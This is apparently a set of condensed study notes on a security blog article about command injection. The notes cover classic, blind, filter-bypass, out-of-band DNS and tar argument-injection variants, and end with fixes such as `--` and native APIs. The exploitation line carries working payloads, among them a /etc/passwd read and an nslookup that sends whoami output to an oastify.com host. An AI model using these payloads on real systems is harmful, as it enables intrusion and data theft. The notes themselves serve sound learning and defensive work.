# Extracted: Vaadata Command Injection
Source: 05-vaadata-command-injection.md | https://www.vaadata.com/en/blog/what-is-command-injection-exploitations-and-security-best-practices/

- Vuln type / sub-variant: classic, blind, filter-bypass (IFS), OOB DNS, argument injection (tar).
- Target type: PHP dig/ping app; newsletter subscribe (blind); tar archive builder (argument injection).
- Recon signal: `shell_exec("dig ".$domain)` style; space-stripping filter.
- Root cause: input concatenated into shell, OR passed as escapeshellarg'd argument to a flag-bearing binary.
- Exploitation steps: classic `dig ;cat /etc/passwd`; blind `;sleep 5`; IFS bypass `;sleep${IFS}5`; OOB DNS `&nslookup $(whoami).<sub>.oastify.com&`; argument injection `tar --use-compress-program='sleep 5' -cf /tmp/x /etc/passwd` via `/arg.php?file[]=x&file[]=--use-compress-program&file[]=sleep 5`.
- Bypasses: IFS for space filters.
- Impact: file read, RCE.
- Bounty: n/a (reference).
- Lesson: escapeshellarg does NOT stop argument injection (the values are valid single args but malicious FLAGS, e.g. tar --use-compress-program). Fix argument injection with `--` end-of-options (`touch -- $input`) or `./` prefix for binaries lacking `--` (zip). Avoid system funcs when a native API exists (mkdir() not system("mkdir")).
